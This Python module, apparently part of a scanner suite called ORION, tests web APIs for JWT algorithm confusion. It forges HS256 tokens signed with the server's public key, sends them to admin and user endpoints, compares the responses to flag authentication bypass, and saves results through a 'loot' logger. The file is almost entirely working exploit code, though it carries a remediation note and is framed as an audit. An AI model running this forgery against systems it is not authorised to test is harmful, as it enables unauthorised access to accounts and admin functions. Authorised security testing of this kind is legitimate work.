#!/usr/bin/env python3
"""
ORION - JWT ALGORITHM CONFUSION & KEY SUBSTITUTION AUDITOR
Module: JWT_ALGORITHM_CONFUSION
"""

from __future__ import annotations

import asyncio
import base64
import concurrent.futures
import hashlib
import hmac
import inspect
import json
import time
from typing import Any

import httpx

try:
    from modules.loot_logger import save_session_loot
    from modules.telemetry import stream_proof
except ImportError:
    def save_session_loot(*args: Any, **kwargs: Any) -> None:
        return None

    def stream_proof(*args: Any, **kwargs: Any) -> None:
        return None

MODULE_NAME = "jwt_algorithm_confusion"
VERSION = "1.3"

DEFAULT_ENDPOINTS: list[str] = ["/api/me", "/api/admin", "/api/dashboard"]

ERROR_BODY_MARKERS: tuple[str, ...] = (
    "fatal error:",
    "uncaught runtimeexception",
    "stack trace:",
    "illuminate\\support\\facades",
    "traceback (most recent call last)",
)

SPA_SHELL_MARKERS: tuple[str, ...] = (
    'id="root"',
    'id="__next"',
    'id="__nuxt"',
    "<!doctype html",
    "<html",
)


def _run_coro(coro: Any) -> Any:
    try:
        asyncio.get_running_loop()
    except RuntimeError:
        return asyncio.run(coro)
    with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
        return pool.submit(asyncio.run, coro).result()


async def _maybe_await(value: Any) -> Any:
    if inspect.isawaitable(value):
        return await value
    return value


def base64_url_encode(data: bytes | str) -> str:
    raw = data.encode("utf-8") if isinstance(data, str) else data
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def sign_hs256_jwt(header_obj: dict[str, Any], payload_obj: dict[str, Any], secret_key: bytes) -> str:
    header_b64 = base64_url_encode(json.dumps(header_obj, separators=(",", ":")))
    payload_b64 = base64_url_encode(json.dumps(payload_obj, separators=(",", ":")))
    signing_input = f"{header_b64}.{payload_b64}".encode("ascii")
    signature = hmac.new(secret_key, signing_input, hashlib.sha256).digest()
    return f"{header_b64}.{payload_b64}.{base64_url_encode(signature)}"


def _normalize_public_key_bytes(shared_context: dict[str, Any]) -> bytes | None:
    raw_key = shared_context.get("public_key_pem") or shared_context.get("public_key")
    if isinstance(raw_key, bytes) and raw_key:
        return raw_key
    if isinstance(raw_key, str) and raw_key.strip():
        return raw_key.strip().encode("utf-8")
    return None


def _is_spa_or_error_body(text: str) -> bool:
    lower = (text or "").lower()
    if any(m in lower for m in ERROR_BODY_MARKERS):
        return True
    if any(m in lower for m in SPA_SHELL_MARKERS):
        return True
    return False


class JWTAlgorithmConfusionAuditor:
    def __init__(self, target_url: str, shared_context: dict[str, Any] | None = None) -> None:
        cleaned = (target_url or "").strip()
        if not cleaned:
            raise ValueError("A non-empty target_url is required.")
        if "://" not in cleaned:
            cleaned = f"https://{cleaned}"
        self.target_url = cleaned.rstrip("/")
        self.shared_context = shared_context or {}
        self.findings: list[dict[str, Any]] = []
        self.errors: list[dict[str, Any]] = []
        self.skipped_endpoints: list[str] = []

    async def run_async(self) -> dict[str, Any]:
        public_key_bytes = _normalize_public_key_bytes(self.shared_context)
        verify_tls = bool(self.shared_context.get("verify_tls", True))
        timeout = float(self.shared_context.get("timeout", 8.0))
        endpoints = list(self.shared_context.get("endpoints") or DEFAULT_ENDPOINTS)

        if public_key_bytes is None:
            return {
                "status": "skipped",
                "module": MODULE_NAME,
                "version": VERSION,
                "target": self.target_url,
                "reason": "No RSA/EC public key provided in shared_context; refusing unsigned/placeholder token.",
                "findings_count": 0,
                "errors_count": 0,
                "findings": [],
                "errors": [],
            }

        claims = self.shared_context.get("claims") or {
            "sub": "audit-probe",
            "role": "user",
            "iat": int(time.time()),
        }
        header = {"alg": "HS256", "typ": "JWT"}
        if isinstance(self.shared_context.get("kid"), str) and self.shared_context["kid"]:
            header["kid"] = self.shared_context["kid"]

        candidate_jwt = sign_hs256_jwt(header, claims, public_key_bytes)
        consecutive_failures = 0

        async with httpx.AsyncClient(verify=verify_tls, timeout=timeout) as client:
            for ep in endpoints:
                if consecutive_failures >= 3:
                    self.skipped_endpoints.append(str(ep or ""))
                    continue

                ep_str = str(ep or "")
                url = (
                    f"{self.target_url}{ep_str}"
                    if ep_str.startswith("/")
                    else f"{self.target_url}/{ep_str}"
                )

                try:
                    baseline_resp = await client.get(url)
                    consecutive_failures = 0
                except Exception as exc:
                    consecutive_failures += 1
                    self.errors.append({"endpoint": ep_str, "stage": "baseline", "error": str(exc)})
                    continue

                try:
                    probe_resp = await client.get(
                        url, headers={"Authorization": f"Bearer {candidate_jwt}"}
                    )
                    consecutive_failures = 0
                except Exception as exc:
                    consecutive_failures += 1
                    self.errors.append({"endpoint": ep_str, "stage": "probe", "error": str(exc)})
                    continue

                baseline_auth = baseline_resp.headers.get("www-authenticate", "")
                probe_auth = probe_resp.headers.get("www-authenticate", "")
                status_changed = probe_resp.status_code != baseline_resp.status_code
                length_delta = abs(len(probe_resp.text) - len(baseline_resp.text))
                auth_header_changed = probe_auth != baseline_auth

                if (
                    probe_resp.status_code == 200
                    and not _is_spa_or_error_body(probe_resp.text)
                    and (baseline_resp.status_code in (401, 403) or status_changed or auth_header_changed)
                ):
                    confidence = (
                        "HIGH"
                        if baseline_resp.status_code in (401, 403) and length_delta > 0
                        else "MEDIUM"
                    )
                    finding = {
                        "title": "Potential JWT Algorithm Confusion (RS256 to HS256)",
                        "severity": "HIGH" if confidence == "HIGH" else "MEDIUM",
                        "confidence": confidence,
                        "endpoint": ep_str,
                        "evidence": {
                            "baseline_status": baseline_resp.status_code,
                            "probe_status": probe_resp.status_code,
                            "length_delta": length_delta,
                            "sample": probe_resp.text[:200],
                        },
                        "recommendation": "Enforce asymmetric algorithm verification (e.g., RS256) and reject HMAC keys on RSA verifiers.",
                    }
                    self.findings.append(finding)

                    await _maybe_await(
                        stream_proof(
                            "JWT_CONFUSION_CANDIDATE",
                            ep_str,
                            finding,
                            "JWT algorithm confusion candidate requires verification",
                            {"severity": finding["severity"], "confidence": confidence},
                        )
                    )
                    await _maybe_await(
                        save_session_loot(
                            target=self.target_url,
                            endpoint=ep_str,
                            finding_type="JWT_ALGORITHM_CONFUSION",
                            status=probe_resp.status_code,
                            headers=dict(probe_resp.headers),
                            body=probe_resp.text[:300],
                        )
                    )

        status_val = "partial" if (self.errors or self.skipped_endpoints) else "completed"
        return {
            "status": status_val,
            "module": MODULE_NAME,
            "version": VERSION,
            "target": self.target_url,
            "skipped_endpoints": self.skipped_endpoints,
            "findings_count": len(self.findings),
            "errors_count": len(self.errors),
            "findings": self.findings,
            "errors": self.errors,
        }


async def run_jwt_algorithm_confusion(
    target_url: str = "",
    shared_context: dict[str, Any] | None = None,
    **kwargs: Any,
) -> dict[str, Any]:
    resolved_target = str(target_url or kwargs.get("target") or "").strip()
    if not resolved_target:
        return {
            "status": "error",
            "module": MODULE_NAME,
            "version": VERSION,
            "error": "Missing target URL; refusing to fall back to a default external host.",
        }
    auditor = JWTAlgorithmConfusionAuditor(resolved_target, shared_context)
    return await auditor.run_async()


def run(input_data: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = input_data if isinstance(input_data, dict) else {}
    target = str(
        payload.get("target")
        or payload.get("target_url")
        or payload.get("base_url")
        or ""
    ).strip()
    if not target:
        return {"status": "error", "module": MODULE_NAME, "error": "Missing target URL."}

    shared_context = (
        dict(payload["shared_context"])
        if isinstance(payload.get("shared_context"), dict)
        else {}
    )
    for key in ("endpoints", "public_key", "public_key_pem", "kid", "claims", "verify_tls", "timeout"):
        if key not in shared_context and key in payload:
            shared_context[key] = payload[key]

    try:
        return _run_coro(
            run_jwt_algorithm_confusion(target_url=target, shared_context=shared_context)
        )
    except Exception as exc:
        return {
            "status": "error",
            "module": MODULE_NAME,
            "version": VERSION,
            "target": target,
            "error": str(exc),
        }
